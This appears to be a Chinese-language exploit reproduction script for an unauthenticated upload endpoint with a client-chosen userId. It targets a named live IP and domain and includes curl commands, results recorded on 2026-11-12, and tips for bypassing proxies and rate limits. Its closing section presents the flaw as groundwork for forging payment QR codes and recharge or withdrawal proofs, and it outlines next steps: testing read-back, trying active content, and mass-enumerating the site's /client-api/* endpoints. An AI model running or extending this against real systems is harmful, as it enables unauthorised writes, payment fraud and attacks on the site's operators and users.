# 会员端 /client-api/common/upload-qrcode 零鉴权上传 + userId 归属由客户端决定
# 目标族：自研会员/代充/LLM 中转站会员端 API，前缀 /client-api/*，Spring Boot :8400
# 本次验证实例：http://152.53.231.189:8400（主站 https://code.ppchat.vip/ 的同源站）
#
# ─── 0. 前置条件 ────────────────────────────────────────────────
# · 零账号、零 Cookie、零 Authorization（这既是前提也是漏洞本体）
# · 一个任意小文件；实测 70B 的合法 1x1 PNG 足够（部分实现会校验图片魔数）
# · curl 必须 --noproxy '*' 直连：平台代理会改写 multipart，是本类目标最大假阴性来源
# · 串行 ≥3s，避免被同站风控打断
# · 端口为 http（8400），不要用 https 打

# 造一个 70B 合法 1x1 PNG
printf '\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB\x60\x82' > zz.png

H=http://<HOST>:8400

# ─── 1. 主判据：裸请求（不带 Authorization、不带 Cookie）────────
curl -sS --noproxy '*' -D uq_noauth.hdr \
  -X POST "$H/client-api/common/upload-qrcode" \
  -F 'file=@zz.png;filename=zz.png;type=image/png' \
  -F 'userId=1000000732' \
  -o uq_noauth.body
cat uq_noauth.hdr; echo; cat uq_noauth.body

# 实测（漏洞成立）：
#   HTTP/1.1 200 OK  / 73B
#   {"code":200,"msg":"f390a562-5130-4537-92e8-a116522bfe19.png","data":null}
# 安全实现应当是 401/403，或至少拒绝匿名写入。
# 注意：回显只给 UUID 文件名（msg 字段），没有相对/绝对 URL；
#       落盘目录与能否公开回读需另行定位（静态目录 / 对象存储），本 finding 未给出。

# ─── 2. userId 不校验存在性，也不校验归属 ──────────────────────
# 换成不存在的 userId（可同时带一枚自建账号的 Bearer，不影响结果）
curl -sS --noproxy '*' -X POST "$H/client-api/common/upload-qrcode" \
  -H "Authorization: Bearer <自有JWT>" \
  -F 'file=@zz.png;filename=zz.png;type=image/png' \
  -F 'userId=999999999'
# 实测：200 / 73B / {"code":200,"msg":"6db1631a-b76a-4fc4-8191-756a3e71bce9.png","data":null}
#       ⇒ 不校验 userId 是否存在；归属判定完全由客户端给的值决定

# 换成另一个自建账号的 userId
curl -sS --noproxy '*' -X POST "$H/client-api/common/upload-qrcode" \
  -F 'file=@zz.png;filename=zz.png;type=image/png' \
  -F 'userId=1000000725'
# 实测：200 / 73B / {"code":200,"msg":"92624430-cf3c-42f5-a0b7-09d06243de59.png","data":null}

# ─── 3. 负控：删掉 userId 字段 ────────────────────────────────
curl -sS --noproxy '*' -X POST "$H/client-api/common/upload-qrcode" \
  -H "Authorization: Bearer <自有JWT>" \
  -F 'file=@zz.png;filename=zz.png;type=image/png'
# 实测：200 / 54B / {"code":500,"msg":"用户信息不存在","data":null}
#       ⇒ 服务端取的就是 body.userId，不会回落到会话身份
#       （若回落到会话身份，带 Bearer 时这一发应当成功——这正是判据关键）

# ─── 4. 三发定型判据表 ────────────────────────────────────────
# 形态                        安全实现            实测(2026-11-12)              说明
# 裸 multipart + userId       401/403             200 + uuid.png                匿名写入成立
# userId=不存在的 999999999   4xx 参数非法         200 + uuid.png                不校验存在性
# 删除 userId                 4xx 缺参数           500「用户信息不存在」         读 body.userId，不回落会话
# 三发缺一不可：只做第 1 发会把「服务端其实用了会话身份但你恰好没带」误判成漏洞。

# ─── 5. 失败时的常见原因（先排除这些再下结论）─────────────────
# a) 走了代理：multipart 被改写 → 000 / 403 / 空响应。加 --noproxy '*'，必要时 unset *_proxy
# b) 字段名写错：必须是 file 与 userId；用 --form-string 或 -F 'userId=123' 纯文本字段
# c) 用了 https 打 8400，或域名解析到了别的节点（同站还有 ai.<主域>:443 第二入口）
# d) 文件不合法（非图片）被下游拦：先用 70B 真实 PNG 建立基线
# e) 目标已修复：返回 401 / {"code":401,...}，此时改试同前缀其它 upload 端点

# ─── 6. 复用价值与进阶方向（本 finding 未闭环的部分）────────
# · 该端点是会员端「收款码/二维码」上传位，匿名可写 + 归属 userId 可控，
#   属于伪造收款码、伪造充值/提现凭证类材料的前置原语（资金下发链路的前置面）。
# · 下一步：定位 UUID 文件名对应的静态路径/对象存储，验证能否匿名回读；
#   若能回读且扩展名/Content-Type 不受限，再评估同源主动内容与更大影响。
# · 同前缀端点混挂鉴权（同族 28 条 401 vs 少数 200）是这一族站的稳定特征，
#   批量枚举 /client-api/* 时可把「200 且响应体含业务字段」作为唯一命中口径。